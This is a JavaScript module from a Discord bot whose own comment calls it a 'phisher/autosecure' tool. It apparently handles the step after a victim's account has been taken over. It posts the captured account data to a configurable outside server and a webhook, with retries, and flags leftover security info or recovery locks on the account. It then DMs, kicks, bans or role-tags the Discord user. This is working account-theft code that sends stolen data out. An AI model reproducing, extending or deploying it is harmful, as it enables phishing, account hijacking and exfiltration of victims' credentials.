const { queryParams } = require('../../../db/db');
const validEmail = require('../emails/validEmail');
const { isvalidwebhook, isUrl } = require('../process/helpers');
const { EmbedBuilder, ActionRowBuilder, ButtonBuilder, ButtonStyle } = require('discord.js');
const axios = require('axios');

async function aftersecure(msg, shouldaftersecure, userId, settings, client, server_id, user, email, acc) {
    console.log('[AFTERSECURE] Starting with parameters:', {
        shouldaftersecure,
        userId,
        server_id,
        user,
        email: email ? 'REDACTED' : null,
        hasSettings: !!settings
    });

    if (!shouldaftersecure) {
        console.log('[AFTERSECURE] Skipping - shouldaftersecure is false');
        return false;
    }


  //  console.log(`Aftersecure received msg: ${JSON.stringify(msg)}`)



  /*
    Post in edit phisher/autosecure settings
  */

    if (settings.postserver && isUrl(settings.postserver)) {
        let attempts = 0;
        let success = false;

        while (attempts < 3 && !success) {
            try {
                await axios.post(settings.postserver, acc, {
                    headers: {
                        "Content-Type": "application/json",
                        "sender": "tuff_future1"
                    }
                });
                success = true;
            } catch (error) {
                attempts++;
                console.error(`Failed to post to server (attempt ${attempts}): ${error}`);
                if (attempts < 3) {
                    await new Promise(resolve => setTimeout(resolve, 1000 * attempts)); 
                }
            }
        }
    }



    if (acc?.proofVerification && acc.proofVerification.verified === false) {
        const warnText = `Proof Verification Warning for ${acc.email || email || "account"}: ${acc.proofVerification.summary}`;
        console.warn(`[AFTERSECURE] ${warnText}`);
        await handlefailedaftersecure(client, warnText);
    }

    if (settings.webhook && (await isvalidwebhook(settings.webhook))) {
        try {
            let webhookMsg = msg;
            if (acc?.proofVerification && acc.proofVerification.verified === false && Array.isArray(msg?.embeds)) {
                const warnEmbed = new EmbedBuilder()
                    .setColor(0xF06BCB)
                    .setTitle("Proof Verification Warning")
                    .setDescription(`Old security info or a 30-day pending lock may still remain: **${acc.proofVerification.summary}**`)
                    .setTimestamp();
                webhookMsg = { ...msg, embeds: [warnEmbed, ...msg.embeds.slice(0, 9)] };
            }
            await sendToWebhook(settings.webhook, webhookMsg);
        } catch (error) {
            console.error('Failed to send to webhook:', error);
            await handlefailedaftersecure(client, `Failed to send to webhook: ${error.message}`);
        }
    }


    if (settings.blacklistemails && email) {
        try {
            await addBlacklistemail(client, email);
        } catch (error) {
            console.error('Failed to blacklist email:', error);
            await handlefailedaftersecure(client, `Failed to blacklist email`);
        }
    }

    try {
        const ex = settings.extra_settings ? JSON.parse(settings.extra_settings) : {};
        if (ex.verified_role && server_id && userId && client) {
            const g = client.guilds.cache.get(server_id) || await client.guilds.fetch(server_id).catch(() => null);
            const m = g ? await g.members.fetch(userId).catch(() => null) : null;
            if (m && !m.roles.cache.has(String(ex.verified_role))) {
                await m.roles.add(String(ex.verified_role)).catch(() => {});
            }
        }
        if (ex.auto_ping && ex.auto_ping_channel && userId && client) {
            const pch = await client.channels.fetch(String(ex.auto_ping_channel)).catch(() => null);
            if (pch && pch.isTextBased?.()) {
                await pch.send({ content: `<@${userId}> verified **${acc?.newName || acc?.oldName || 'account'}**!` }).catch(() => {});
            }
        }
    } catch (_) {}

    const { aftersecure: afterSecureState } = settings;

    if (!afterSecureState) {
        console.log("[AFTERSECURE] No after-secure state set.");
        return false;
    }

    console.log('[AFTERSECURE] Processing after-secure state:', afterSecureState);

    try {
        let parsedState;
        if (typeof afterSecureState === 'string' && afterSecureState.startsWith('{')) {
            parsedState = JSON.parse(afterSecureState);
        } else {
            parsedState = { type: afterSecureState };
        }

        const { type, value } = parsedState;

        switch (type) {
            case 'dmpreset':
             //   console.log(`dm preset:`)
                return await handledmpreset(userId, value, client, server_id);
            case 'kick':
                return await kickUser(userId, client, server_id);
            case 'ban':
                return await banUser(userId, client, server_id);
            case 'role':
                if (value) {
                    return await assignRole(userId, value, client, server_id);
                }
                console.error("Role ID is missing for 'role' after-secure state.");
                await handlefailedaftersecure(client, "Missing the role to give the user, report this!");
                return false;
            case 'dm':
                if (value) {
                    return await sendDM(userId, value, client, server_id);
                }
                console.error("Message is missing for 'dm' after-secure state.");
                await handlefailedaftersecure(client, "Missing the message to dm the user, report this!");
                return false;
            case 'nothing':
                console.log("No action taken for after-secure state: nothing.");
                return true;
            case 'blacklist':
                return await addBlacklist(client, userId);
            case 'blacklistemail':
                if (!email) {
                    await handlefailedaftersecure(client, "Missing the email to blacklist, report this!");
                    return false;
                }
                return await addBlacklistemail(client, email);
            default:
                console.error(`Unknown after-secure state: ${type}`);
                await handlefailedaftersecure(client, `Unknown aftersecure type, report this!`);
                return false;
        }
    } catch (error) {
        console.error("Error processing after-secure state:", error);
        await handlefailedaftersecure(client, `Failed (unknown error)`);
        return false;
    }
}

async function handledmpreset(userId, presetname, client, server_id) {
    try {

        const guild = await client.guilds.fetch(server_id).catch(() => null);
        if (!guild) {
            throw new Error('Guild not found');
        }

        const member = await guild.members.fetch(userId).catch(() => null);
        if (!member) {
            throw new Error('User not found in server');
        }

   
        const preset = await client.queryParams(
            "SELECT * FROM presets WHERE user_id=? AND name=?",
            [client.username, presetname]
        );

        if (!preset || preset.length === 0) {
            throw new Error(`Preset "${presetname}" not found`);
        }

        const presetData = preset[0];
        const user = await client.users.fetch(userId).catch(() => null);
        if (!user) {
            throw new Error('User not found');
        }

        let responseOptions = {};
        
        // Handle preset message (embed)
        if (presetData.preset) {
            try {
                const embedJson = JSON.parse(presetData.preset);
                const embed = new EmbedBuilder(embedJson);
                responseOptions.embeds = [embed];
            } catch (error) {
                console.error('Failed to parse preset embed:', error);
                throw new Error('Invalid embed format in preset');
            }
        }

        // Handle button if available
        if (presetData.buttonlabel && presetData.buttonlink) {
            const row = new ActionRowBuilder().addComponents(
                new ButtonBuilder()
                    .setLabel(presetData.buttonlabel)
                    .setURL(presetData.buttonlink)
                    .setStyle(ButtonStyle.Link)
            );
            responseOptions.components = [row];
        }

        // Send the DM
        await user.send(responseOptions);
        console.log(`Successfully sent DM preset "${presetname}" to user ${userId}`);
        return true;
    } catch (error) {
        console.error(`Failed to send DM preset to user ${userId}:`, error);
        await handlefailedaftersecure(client, `Failed to send DM preset to user ${userId}: ${error.message}`);
        return false;
    }
}

async function kickUser(userId, client, server_id) {
    try {
        console.log(`Attempting to kick user ${userId} from server ${server_id}`);
        const guild = await client.guilds.fetch(server_id);
        if (!guild) {
            throw new Error('Guild not found');
        }

        const member = await guild.members.fetch(userId);
        if (!member) {
            throw new Error('User not found in server');
        }

        if (!member.kickable) {
            throw new Error('Bot lacks permissions to kick this user');
        }

        await member.kick();
        console.log(`Successfully kicked user ${userId}`);
        return true;
    } catch (error) {
        console.error(`Failed to kick user ${userId}:`, error);
        await handlefailedaftersecure(client, `Failed to kick user ${userId}: ${error.message}`);
        return false;
    }
}

async function banUser(userId, client, server_id) {
    try {
        console.log(`Attempting to ban user ${userId} from server ${server_id}`);
        const guild = await client.guilds.fetch(server_id);
        if (!guild) {
            throw new Error('Guild not found');
        }

        const member = await guild.members.fetch(userId);
        if (!member) {
            throw new Error('User not found in server');
        }

        if (!member.bannable) {
            throw new Error('Bot lacks permissions to ban this user');
        }

        await member.ban();
        console.log(`Successfully banned user ${userId}`);
        return true;
    } catch (error) {
        console.error(`Failed to ban user ${userId}:`, error);
        await handlefailedaftersecure(client, `Failed to ban user ${userId}: ${error.message}`);
        return false;
    }
}

async function assignRole(userId, roleId, client, server_id) {
    try {
        console.log(`Attempting to assign role ${roleId} to user ${userId} in server ${server_id}`);
        const guild = await client.guilds.fetch(server_id);
        if (!guild) {
            throw new Error('Guild not found');
        }

        const member = await guild.members.fetch(userId);
        if (!member) {
            throw new Error('User not found in server');
        }

        const role = guild.roles.cache.get(roleId);
        if (!role) {
            throw new Error(`Role ${roleId} not found`);
        }

        if (!member.manageable) {
            throw new Error('Bot lacks permissions to manage this user');
        }

        if (member.roles.cache.has(roleId)) {
            console.log(`User ${userId} already has role ${roleId}`);
            return true;
        }

        await member.roles.add(role);
        console.log(`Successfully assigned role ${roleId} to user ${userId}`);
        return true;
    } catch (error) {
        console.error(`Failed to assign role to user ${userId}:`, error);
        await handlefailedaftersecure(client, `Failed to assign role to user ${userId}: ${error.message}`);
        return false;
    }
}

async function sendDM(userId, message, client, server_id) {
    try {
        console.log(`Attempting to send DM to user ${userId}`);
        
        // Verify user is in server first
        const guild = await client.guilds.fetch(server_id).catch(() => null);
        if (!guild) {
            throw new Error('Guild not found');
        }

        const member = await guild.members.fetch(userId).catch(() => null);
        if (!member) {
            throw new Error('User not found in server');
        }

        const user = await client.users.fetch(userId);
        if (!user) {
            throw new Error('User not found');
        }

        // Try to parse as embed JSON, fallback to plain text
        try {
            const embedJson = JSON.parse(message);
            const embed = new EmbedBuilder(embedJson);
            await user.send({ embeds: [embed] });
        } catch {
            // Not valid JSON, send as plain message
            await user.send(message);
        }

        console.log(`Successfully sent DM to user ${userId}`);
        return true;
    } catch (error) {
        console.error(`Failed to send DM to user ${userId}:`, error);
        await handlefailedaftersecure(client, `Failed to send DM to user ${userId}: ${error.message}`);
        return false;
    }
}

async function addBlacklistemail(client, email) {
    try {
        if (!validEmail(email)) {
            throw new Error('Invalid email format');
        }

        const exists = await client.queryParams(
            `SELECT 1 FROM blacklistedemails WHERE client_id = ? AND email = ?`,
            [client.username, email]
        );

        if (exists.length > 0) {
            console.log("Email already blacklisted");
            return true;
        }

        await client.queryParams(
            `INSERT INTO blacklistedemails (client_id, email) VALUES (?, ?)`,
            [client.username, email]
        );

        return true;
    } catch (error) {
        console.error('Error inserting email into blacklist:', error);
        await handlefailedaftersecure(client, `Failed to blacklist email: ${error.message}`);
        return false;
    }
}

async function handlefailedaftersecure(client, reason) {
    try {
        let ownerid = client.username;
        let botnumber = client.botnumber;
        
        const mainsettings = await queryParams(
            `SELECT * FROM autosecure WHERE user_id=? AND botnumber=?`,
            [ownerid, botnumber]
        );

        if (!mainsettings || mainsettings.length === 0) {
            return;
        }

        const settings = mainsettings[0];
        const [channelId, guildId] = settings.logs_channel?.split("|") || [];

        if (!channelId || !guildId) {
            return;
        }

        const embed = new EmbedBuilder()
            .setTitle("After-secure failed")
            .setColor(0xff0000)
            .setDescription(reason)
            .setTimestamp();

        const guild = await client.guilds.fetch(guildId);
        const channel = await guild.channels.fetch(channelId);
        
        if (channel) {
            await channel.send({ embeds: [embed] });
        }
    } catch (err) {
        console.error('Failed to send after-secure failure message:', err);
    }
}

async function addBlacklist(client, userId) {
    try {
        const clientId = client.username;
        const exists = await client.queryParams(
            `SELECT 1 FROM blacklisted WHERE client_id = ? AND user_id = ?`,
            [clientId, userId]
        );

        if (exists.length > 0) {
            console.log(`User ${userId} already blacklisted`);
            return true;
        }

        await client.queryParams(
            `INSERT INTO blacklisted (client_id, user_id) VALUES (?, ?)`,
            [clientId, userId]
        );
        
        console.log(`User ${userId} successfully blacklisted`);
        return true;
    } catch (error) {
        console.error(`Failed to blacklist user ${userId}:`, error);
        await handlefailedaftersecure(client, `Failed to blacklist user ${userId}: ${error.message}`);
        return false;
    }
}

const _webhookRetryQueue = [];
let _webhookRetryTimer = null;

function enqueueWebhookRetry(webhookUrl, finalPayload) {
    if (_webhookRetryQueue.length >= 100) _webhookRetryQueue.shift();
    _webhookRetryQueue.push({
        webhookUrl,
        finalPayload,
        attempts: 0,
        nextAttemptAt: Date.now() + 15000
    });
    if (!_webhookRetryTimer) {
        _webhookRetryTimer = setInterval(async () => {
            if (_webhookRetryQueue.length === 0) return;
            const now = Date.now();
            for (let i = _webhookRetryQueue.length - 1; i >= 0; i--) {
                const item = _webhookRetryQueue[i];
                if (now < item.nextAttemptAt) continue;
                item.attempts++;
                try {
                    await axios.post(item.webhookUrl, item.finalPayload, {
                        headers: { 'Content-Type': 'application/json' },
                        timeout: 10000
                    });
                    console.log(`[WEBHOOK RETRY] Delivered queued webhook on attempt ${item.attempts}`);
                    _webhookRetryQueue.splice(i, 1);
                } catch (err) {
                    if (item.attempts >= 5) {
                        console.error(`[WEBHOOK RETRY] Dropping webhook after ${item.attempts} attempts:`, err.message);
                        _webhookRetryQueue.splice(i, 1);
                    } else {
                        item.nextAttemptAt = Date.now() + Math.min(120000, 15000 * Math.pow(2, item.attempts));
                    }
                }
            }
        }, 15000);
        if (typeof _webhookRetryTimer.unref === 'function') _webhookRetryTimer.unref();
    }
}

async function sendToWebhook(webhookUrl, msg) {
    try {
        const cleanMessage = {
            content: msg.content || null,
            embeds: msg.embeds ? msg.embeds.map(embed => ({
                title: embed.title || null,
                description: embed.description || null,
                url: embed.url || null,
                color: embed.color || null,
                fields: embed.fields ? embed.fields.map(field => ({
                    name: field.name || '',
                    value: field.value || '',
                    inline: field.inline || false
                })) : [],
                timestamp: embed.timestamp || null,
                footer: embed.footer ? {
                    text: embed.footer.text || '',
                    icon_url: embed.footer.icon_url || null
                } : null,
                image: embed.image ? { url: embed.image.url || null } : null,
                thumbnail: embed.thumbnail ? { url: embed.thumbnail.url || null } : null,
                author: embed.author ? {
                    name: embed.author.name || '',
                    url: embed.author.url || null,
                    icon_url: embed.author.icon_url || null
                } : null
            })) : []
        };

        if (cleanMessage.embeds && cleanMessage.embeds.length === 0) {
            delete cleanMessage.embeds;
        }

        const finalPayload = JSON.parse(JSON.stringify(cleanMessage, (key, value) => {
            return value === null ? undefined : value;
        }));

        let lastErr = null;
        for (let attempt = 1; attempt <= 3; attempt++) {
            try {
                await axios.post(webhookUrl, finalPayload, {
                    headers: { 'Content-Type': 'application/json' },
                    timeout: 10000
                });
                console.log('Successfully sent to webhook');
                return true;
            } catch (err) {
                lastErr = err;
                const retryAfterMs = err?.response?.data?.retry_after
                    ? Math.ceil(Number(err.response.data.retry_after) * 1000)
                    : 1500 * attempt;
                if (attempt < 3) {
                    await new Promise(r => setTimeout(r, Math.min(10000, retryAfterMs)));
                }
            }
        }
        enqueueWebhookRetry(webhookUrl, finalPayload);
        throw lastErr;
    } catch (error) {
        console.error('Failed to send to webhook (queued for retry):', error.message);
        throw error;
    }
}

module.exports = aftersecure;